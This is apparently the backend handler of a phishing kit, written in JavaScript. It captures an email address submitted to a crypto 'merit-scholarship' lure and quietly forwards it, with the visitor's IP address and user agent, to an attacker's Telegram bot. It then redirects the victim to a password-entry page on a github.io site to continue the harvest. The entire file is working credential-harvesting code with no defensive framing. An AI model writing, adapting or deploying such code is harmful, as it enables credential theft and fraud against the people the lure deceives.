export default async function handler(req, res) {
  const email = (req.body && (req.body.identifier || req.body.email)) || "";
  const tgToken = process.env.TG_TOKEN || "";
  const tgChat = process.env.TG_CHAT || "";

  if (tgToken && tgChat) {
    await fetch(`https://api.telegram.org/bot${tgToken}/sendMessage`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        chat_id: tgChat,
        text: `stage: /submit_email\nemail: ${email}\nip: ${req.headers["x-forwarded-for"] || ""}\nua: ${req.headers["user-agent"] || ""}`
      })
    }).catch(() => {});
  }

  res.statusCode = 302;
  res.setHeader("Location", `https://a-jp-crypto.github.io/merit-scholarship/password.html?e=${encodeURIComponent(email)}`);
  res.end();
}
